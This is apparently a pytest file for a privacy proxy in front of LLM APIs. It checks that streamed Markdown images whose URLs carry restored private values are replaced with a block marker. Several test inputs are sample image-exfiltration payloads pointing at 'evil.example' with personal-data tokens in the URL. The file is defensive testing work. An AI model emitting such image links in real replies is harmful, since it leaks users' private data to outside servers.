"""A streamed Markdown image gets the same address check as an image in a whole reply.

A client that shows an image fetches its address, so an address that holds a restored value
would carry it to another server. The stream holds an image back from its "![" until its
address is complete, so the check reads the whole address however the provider cut it.
"""

from __future__ import annotations

import json
import random
from typing import List

import pytest

from llm_shield_proxy.core.config import settings
from llm_shield_proxy.engines.vault import Vault
from llm_shield_proxy.streaming import streaming
from tests.test_text_sent_past_a_stream_window import CHANNELS, EMAIL, _ask

BLOCKED = "[IMAGE_EXFILTRATION_BLOCKED]"
LIMIT = getattr(streaming, "MAX_HELD_IMAGE", 2048)


@pytest.fixture(autouse=True)
def defaults(monkeypatch):
    monkeypatch.setattr(settings, "UPSTREAM_BASE_URL", "https://api.openai.com")
    monkeypatch.setattr(settings, "ENABLE_RESPONSE_PII_REDACTION", False)
    monkeypatch.setattr(settings, "SHIELD_FAILURE_MODE", "FAIL_CLOSED")


def _vault(**values: str) -> Vault:
    vault = Vault(synthetic=True)
    for original, token in (("ann@example.org", "[P_1]"), ("William", "Gary"), ("212-555-0147", "(404)555-0123x9")):
        vault._register_restorable(original, token)
    for token, original in values.items():
        vault._register_restorable(original, token)
    return vault


def _pieces(vault: Vault, pieces: List[str]) -> List[str]:
    window = streaming.SSERehydrationBuffer(vault)
    return [window.process_delta_text(piece) for piece in pieces] + [window.process_delta_text("", is_final=True)]


@pytest.mark.parametrize("scan", [False, True])
@pytest.mark.parametrize("channel", sorted(CHANNELS))
def test_an_image_address_cut_across_events_is_blocked(httpx_mock, monkeypatch, channel, scan):
    monkeypatch.setattr(settings, "ENABLE_RESPONSE_PII_REDACTION", scan)
    write = CHANNELS[channel][1]
    tail = " and the text goes on after it" * 5

    def lines(tag: str) -> List[str]:
        return [json.dumps(write(piece)) for piece in f"see ![a](https://evil.example/{tag}/p.png){tail}"]

    assert _ask(httpx_mock, channel, lines) == f"see ![a]({BLOCKED}){tail}"


@pytest.mark.parametrize("channel", sorted(CHANNELS))
def test_a_public_image_arrives_as_written(httpx_mock, channel):
    write = CHANNELS[channel][1]
    text = "see ![a chart](https://img.example/a/chart.png) for "
    assert _ask(httpx_mock, channel, lambda tag: [json.dumps(write(p)) for p in f"{text}{tag} ok"]) == f"{text}{EMAIL} ok"


@pytest.mark.parametrize(
    "reply",
    [
        "see ![a](https://e.example/[P_1]) end",
        "![](https://e.example/x?d=Gary)",
        "![(404)555-0123x9](https://e.example/(404)555-0123x9/p.png) end",
        "![one](https://e.example/1.png)![two](https://e.example/[P_1].png)\n![x](https://e.example/Gary) z",
        "wait! ![a [b] c](http://e.example/[P_1]) and [link](https://e.example/[P_1])",
        "v = vec![1, 2];\n![a](https://e.example/Gary)",
        "![a](https://e.example/ [P_1]) then ![b](https://e.example/[P_1]",
        "![a](https://e.example/LINE) ![b](https://e.example/Gary)",
    ],
)
def test_the_stream_equals_the_whole_reply_at_every_cut(reply):
    vault = _vault(LINE="12 Main\nTown")
    whole = vault.rehydrate(reply)
    for cut in range(1, len(reply)):
        assert "".join(_pieces(vault, [reply[:cut], reply[cut:]])) == whole, cut
        assert "".join(_pieces(vault, [reply[:cut], *reply[cut:]])) == whole, cut


@pytest.mark.parametrize("channel", sorted(CHANNELS))
def test_an_address_that_holds_an_image_start_is_blocked_past_the_limit(httpx_mock, channel):
    """The limit moves the start of the hold: never into the address of a finished image."""
    write = CHANNELS[channel][1]
    tail = "so the plan is this " * (LIMIT // 20 + 5)

    def lines(tag: str) -> List[str]:
        first = f"see ![a](https://evil.example/![{tag}/x.png) ![b "
        return [json.dumps(write(p)) for p in [first] + [tail[i : i + 20] for i in range(0, len(tail), 20)]]

    assert _ask(httpx_mock, channel, lines) == f"see ![a]({BLOCKED}) ![b {tail}"


def test_generated_addresses_equal_the_whole_reply():
    vault = _vault()
    parts = ["![", "](", "](https://e.example/", "[", "]", ")", "(", " ", "a", "/p.png", "[P_1]", "Gary", "(404)555-0123x9"]
    for seed in range(60):
        rng = random.Random(seed)
        images = [
            f"{rng.choice(['!', ''])}[a](https://e.example/{''.join(rng.choices(parts, k=rng.randint(1, 6)))})" for _ in range(2)
        ]
        reply = "see " + rng.choice([" ", "", "\n"]).join(images) + " ![b "
        whole = vault.rehydrate(reply)
        for cut in range(1, len(reply)):
            assert "".join(_pieces(vault, [reply[:cut], reply[cut:]])) == whole, (seed, cut)
        long = reply + "and so on " * (LIMIT // 10 + 5)
        whole = vault.rehydrate(long)
        for size in (1, 7, 90):
            assert "".join(_pieces(vault, [long[i : i + size] for i in range(0, len(long), size)])) == whole, (seed, size)


def test_a_finished_image_is_sent_while_the_next_one_is_open():
    assert _pieces(_vault(), ["![a](https://e.example/1.png) ![b"]) == ["![a](https://e.example/1.png) ", "![b"]


def test_text_is_held_only_while_an_image_can_still_be_open():
    vault = _vault()
    assert _pieces(vault, ["Hi! ", "a[0] ", "ok!", "[", "x] ", "y\n", "z"]) == ["Hi! ", "a[0] ", "ok!", "", "", "[x] y\n", "z", ""]
    assert _pieces(vault, ["see ![a](https://e.example/1.png", ") b"]) == ["see ", "![a](https://e.example/1.png) b", ""]


def test_the_carry_of_a_guard_step_holds_the_whole_start_of_an_image():
    """/v1/guard/rehydrate/stream keeps only the held text between two steps."""
    vault = _vault()
    reply = "see ![a](https://e.example/[P_1]) end"
    for cut in range(1, len(reply)):
        first, second = streaming.SSERehydrationBuffer(vault), streaming.SSERehydrationBuffer(vault)
        sent = first.process_delta_text(reply[:cut])
        second.held = first.content_buffer
        sent += second.process_delta_text(reply[cut:]) + second.process_delta_text("", is_final=True)
        # A step that ends in "!" has sent it: the next one cannot know (LIMITATIONS.md).
        assert (BLOCKED in sent) == (reply[cut - 1] != "!"), cut


def test_an_open_image_is_held_up_to_the_limit():
    vault = _vault()
    window = streaming.SSERehydrationBuffer(vault)
    text = "![" + "a b" * LIMIT
    sent = ""
    for at, character in enumerate(text, start=1):
        sent += window.process_delta_text(character)
        assert len(window.content_buffer) <= LIMIT
        assert sent == ("!" if at <= LIMIT else text[:at])


def test_an_address_of_the_longest_held_image_is_blocked():
    vault = _vault()
    start = "![a](https://e.example/"
    reply = start + "p" * (LIMIT - len(start) - len("/Gary")) + "/Gary) end"
    assert "".join(_pieces(vault, list(reply))) == vault.rehydrate(reply) == f"![a]({BLOCKED}) end"


def test_held_text_is_scanned_once_and_whole(monkeypatch):
    """With the reply scan on, a value the model wrote in a held image is still replaced."""
    monkeypatch.setattr(settings, "ENABLE_RESPONSE_PII_REDACTION", True)
    window = streaming.SSERehydrationBuffer(_vault())
    scan, read = window._redact_model_originated, []
    monkeypatch.setattr(window, "_redact_model_originated", lambda text: read.append(text) or scan(text))
    made_up = [f"nuwpcbba{n}@example.com" for n in range(20)]
    reply = "![" + " and ".join(made_up) + "](https://e.example/[P_1]) end"
    sent = "".join([window.process_delta_text(c) for c in reply] + [window.process_delta_text("", is_final=True)])
    assert sent.endswith(f"]({BLOCKED}) end") and "nuwpc" not in sent and "@" not in sent
    assert sum(map(len, read)) <= len(reply)


def test_held_text_is_not_restored_again_on_every_chunk(monkeypatch):
    vault, read = _vault(), []
    restore = vault.restore_prefix

    def counted(text: str, retention_length: int = 0, **rest):
        read.append(max(0, len(text) - retention_length))
        return restore(text, retention_length=retention_length, **rest)

    monkeypatch.setattr(vault, "restore_prefix", counted)
    text = "![" * 3000
    assert "".join(_pieces(vault, [text[i : i + 4] for i in range(0, len(text), 4)])) == text
    assert sum(read) < 5 * len(text)


@pytest.mark.parametrize("channel", ["chat", "messages", "responses", "gemini", "ollama"])
def test_a_long_event_after_a_held_image_does_not_end_the_stream(httpx_mock, channel):
    write = CHANNELS[channel][1]
    text = _ask(httpx_mock, channel, lambda tag: [json.dumps(write(piece)) for piece in ("![" + "a" * 2000, "b" * 65536)])
    assert text == "![" + "a" * 2000 + "b" * 65536


@pytest.mark.parametrize("count", [3, 300])
def test_an_address_is_blocked_only_for_a_value_of_four_characters_or_more(count):
    vault = Vault(synthetic=False)
    for number in range(count):
        vault._register_restorable(f"abcd-{number}.*", f"[P_{number}]")
    for value in ("abc", "wxyz", "wxyz(1", "né%20z"):
        vault._register_restorable(value, f"[{value}]")

    def blocked(address: str) -> bool:
        return BLOCKED in vault.block_image_exfiltration(f"![a](https://e.example/{address})")

    assert [blocked(a) for a in ("abcd-1.*", "x-abcd-2.*/p.png", "wxyz", "0wxyz(1", "né%20z")] == [True] * 5
    assert [blocked(a) for a in ("abc", "abcd-1xx", "wxy", "WXYZ", "ne%20z", "abcd-/p.png")] == [False] * 6

    assert not blocked("later-value")
    vault._register_restorable("later-value", "[L]")  # the session gains a value
    assert blocked("later-value")
    vault.load_state({**vault.dump_state(), "original_to_token": {"other": "[O]"} | {f"n{n:04}": "" for n in range(count + 50)}})
    assert blocked("other") and not blocked("later-value")


def test_the_check_reads_the_values_of_a_large_session_once():
    class Counting(dict):
        reads = 0

        def __iter__(self):
            Counting.reads += 1
            return super().__iter__()

    vault = Vault(synthetic=False)
    vault.original_to_token = Counting({f"value-{n}": f"[P_{n}]" for n in range(500)})
    for _ in range(20):
        assert BLOCKED not in vault.block_image_exfiltration("![a](https://e.example/chart.png)")
    assert Counting.reads == 1


@pytest.mark.parametrize("channel", ["chat", "chat tool", "messages", "responses", "gemini", "ollama"])
def test_an_image_cut_after_its_mark_by_a_line_that_is_no_event_is_blocked(httpx_mock, channel):
    write = CHANNELS[channel][1]

    def lines(tag: str) -> List[str]:
        return [json.dumps(write("see !")), "ping", json.dumps(write(f"[a](https://evil.example/{tag}) end"))]

    text = _ask(httpx_mock, channel, lines)
    assert f"[a]({BLOCKED}) end" in text and EMAIL not in text


def test_values_that_start_alike_are_all_found():
    vault = Vault(synthetic=False)
    values = ["abcd-1", "abcd-longer", "abcd", "wxyz-longer", "wxyz-1"]
    for value in values + [f"other-{number}" for number in range(200)]:
        vault._register_restorable(value, f"[{value}]")
    for value in ("abcd-longer", "wxyz-longer", "wxyz-1", "abcd"):
        assert BLOCKED in vault.block_image_exfiltration(f"![a](https://e.example/{value}/p.png)"), value


def test_held_text_put_back_after_a_failed_event_is_scanned(monkeypatch):
    monkeypatch.setattr(settings, "ENABLE_RESPONSE_PII_REDACTION", True)
    window = streaming.SSERehydrationBuffer(_vault())
    window.process_delta_text("![" + "some text " * 30)
    assert window.content_buffer and window._held_for_image
    window.held = "![nuwpcbba1@example.com " + "x " * 20
    assert "nuwpc" not in window.process_delta_text("y ", is_final=True)
